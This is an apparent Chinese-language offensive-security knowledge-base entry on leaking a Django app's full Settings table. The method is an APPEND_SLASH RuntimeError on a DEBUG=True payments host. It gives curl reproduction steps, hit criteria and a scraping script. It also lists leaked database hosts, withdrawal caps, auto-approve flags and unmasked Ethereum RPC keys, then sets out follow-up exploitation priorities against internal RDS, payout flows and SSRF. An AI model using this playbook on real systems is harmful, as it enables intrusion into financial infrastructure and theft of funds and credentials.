# Django DEBUG=True：APPEND_SLASH 缺尾斜杠 POST → RuntimeError technical 500 泄露完整 Settings

## 一句话
`POST /api/v1/webhooks/<provider>`（**不带结尾斜杠**）让 CommonMiddleware 的 APPEND_SLASH 重定向逻辑抛 `RuntimeError`；异常在中间件层，DRF 的自定义 `EXCEPTION_HANDLER` 接不到，Django 直接渲染 technical 500，匿名回显数百项 Settings 与 traceback。

## 为什么只有这个向量能出 Settings
- 项目在 `REST_FRAMEWORK.EXCEPTION_HANDLER` 配了 `apps.core.exceptions.custom_exception_handler`：
  视图内任何异常（非 dict JSON body、畸形签名头等）都被转成通用 JSON：
  `500 {"error":"internal_server_error","detail":"An unexpected error occurred."}`（约 74 字节，无 traceback）。
- APPEND_SLASH 的 `RuntimeError` 抛在 `django/middleware/common.py`，**在视图 dispatch 之前**，不经过 DRF 异常处理器，所以整页 technical 500 被渲染。
- `DEBUG=True` + `DEBUG_PROPAGATE_EXCEPTIONS=False` 时，技术页包含：Exception、Traceback、Request information、**Settings 表**、URLconf、Local vars。
- 注意区分：Local vars 会被 `SafeExceptionReporterFilter` 按变量名掩码；**Settings 表只按 setting 名掩码**，名字不含 `API|AUTH|TOKEN|KEY|SECRET|PASS|SIGNATURE|HTTP_COOKIE` 的配置（例如 `ETHEREUM_RPC_URL`、`CELERY_BROKER_URL`、`*_CAP_USD`、`*_THRESHOLDS`）值原样输出。

## 前置条件
- 目标 Django `DEBUG = True`（dev/staging 常见，settings 模块名如 `config.settings.development`）
- `APPEND_SLASH = True`（默认），且存在"带斜杠才匹配"的端点（DRF router/`path(".../")` 结尾）
- 反向代理把该前缀放行到 Django；反代未传 `X-Forwarded-Proto`（或 `SECURE_PROXY_SSL_HEADER` 未配），导致 `request.is_secure()` 为假而重定向目标被拼成 https
- 无需任何 Cookie / 凭据 / 签名头
- 执行机有系统代理时必须 `curl --noproxy '*'` / `requests trust_env=False`

## 复现

### 0) 三态基线
```bash
H=https://<PAYMENTS_DEV_HOST>

# a) 带斜杠 → 业务正常（证明端点存在、目标可用）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  -o ok.json -w '%{http_code} %{size_download}\n' \
  "$H/api/v1/webhooks/integration/"
# 实测 200 {"status": "ok", "skipped": "no external_id"}

# b) 视图内异常 → 被自定义 handler 吞掉（证明帧变量路线不通）
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' -d '[]' \
  -o drf500.json -w '%{http_code} %{size_download}\n' \
  "$H/api/v1/webhooks/coinflow/"
# 实测 500 74B {"error":"internal_server_error","detail":"An unexpected error occurred."}

# c) 关键一步：同端点不带结尾斜杠
curl -sS --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  -o ns_integration_.html -w '%{http_code} %{size_download}\n' \
  "$H/api/v1/webhooks/integration"
# 实测 500 101145B，title=RuntimeError at /api/v1/webhooks/integration
```

### 1) 判据
命中需同时满足：
1. 响应 `<title>RuntimeError at <path></title>`，正文含 APPEND_SLASH 相关提示（"You called this URL via POST…"）
2. 体积数十~数百 KB（本例 101145），而带斜杠同请求是 200 小 JSON
3. 正文含 `Using settings module <project>.settings.development` 与 `Settings` 表（本例 382 项）

反例：
- 自定义小 500 / 无 Settings 表 → DEBUG=False
- 100~200B nginx 默认页 → 该前缀没反代进来（先打 GET 技术 404 确认边界，见 kb 969）
- 带斜杠也 500 → 视图 bug，不是本源
- 3xx/308 重定向而非 500 → 反代已正确传 proto 或 `APPEND_SLASH=False`，换 `/__error__/<status>/` 类错误预览路由（见 kb 968）

### 2) 提取 Settings（示例脚本）
```python
import re, html, json

s = open('ns_integration_.html', encoding='utf-8', errors='replace').read()
m = re.search(r'id="settings"', s)
seg = s[m.start():] if m else s

rows = re.findall(
    r'<td class="code"><pre>(.*?)</pre></td>\s*'
    r'<td class="code"><pre>(.*?)</pre></td>',
    seg, re.S)
data = {html.unescape(n).strip(): html.unescape(v).strip() for n, v in rows}
json.dump(data, open('settings_map.json', 'w'), indent=1, ensure_ascii=False)
print(len(data), 'settings')

pat = re.compile(r'DATABASE|RPC|BROKER|REDIS|CAP|LIMIT|THRESHOLD|APPROVE|SECRET|KEY|PASSWORD|URL|HOST')
for k in sorted(data):
    if pat.search(k):
        print(k, '=', data[k])
```

## 泄露内容分类（以本次目标为例，值已脱敏）
| 类别 | setting 名 | 说明 |
|---|---|---|
| 数据层 | `DATABASES.default.HOST/NAME/USER/PORT` | 指向 RDS PostgreSQL 代理主机、库名、账号（如 `...rds.amazonaws.com:5432/<db>`）；`PASSWORD` 通常仍被掩码 |
| 出款/风控契约 | `INSTANT_WITHDRAW_DAILY_CAP_USD`、`LEDGER_SECOND_APPROVER_THRESHOLDS`、`WITHDRAWAL_AUTO_APPROVE`、manual adjustment 日限额开关、ledger 自审批开关 | 直接给出 instant 日限额、二次审批阈值（按币种 USD/USDC/USDT/…）、是否自动放款；本次实测 instant 日限额 70000 USD、second-approver 阈值 1000、`WITHDRAWAL_AUTO_APPROVE=True` |
| 第三方凭据 | `ETHEREUM_RPC_URL` 等 `*_RPC_URL` | 节点服务 URL 内的 API key 原样显示：**名字不含 KEY/SECRET/TOKEN/API，SafeExceptionReporterFilter 不掩码**。脱敏后形如 `https://<node>.ethereum-mainnet.quiknode.pro/<REDACTED>/` |
| 内网拓扑 | `CELERY_BROKER_URL`、后台/API 内部主机名、SSO 配置 | 如 `redis://redis-master.<ns>:6379/<db>`、`<admin>-django.<ns>:8000`、内部 API 主机名、Okta `client_id` |
| 框架结构 | `REST_FRAMEWORK.EXCEPTION_HANDLER`、`DEFAULT_EXCEPTION_REPORTER_FILTER`、已装 app、中间件列表 | 判断后续还能否走帧变量/其它错误页，并定位登录/审批/密钥管理模块 |

## 后续利用优先级
1. 用 DB host/user/库名 + 其它通道泄露的密码，尝试内网 RDS（需先有内网跳板/SSRF）
2. 用未掩码的 RPC key 评估链上资产与出款地址（只读查询，避免写链）
3. 用限额/审批阈值 + URLconf 里的 `withdraw/payout/`、`admin-panel/withdrawals/queue/`、`instant-cap/`、`method-limits/` 还原出款链路；`WITHDRAWAL_AUTO_APPROVE=True` 时重点是自动出款路径
4. 内网主机名交给 SSRF/内网入口测绘（同环境常见图片代理 SSRF 等出口）

## 关联条目
- kb 969：同主机 GET 技术 404 → 完整 URLconf（220 条路由）
- kb 1006：负面情报——自定义 EXCEPTION_HANDLER 吞视图异常 + SafeExceptionReporterFilter 清理帧变量；**本条是它的正面对照：Settings 表仍可读，只是密钥值按 setting 名掩码**
- kb 968：`/__error__/<status>/` 错误预览路由打技术 500（另一主机）
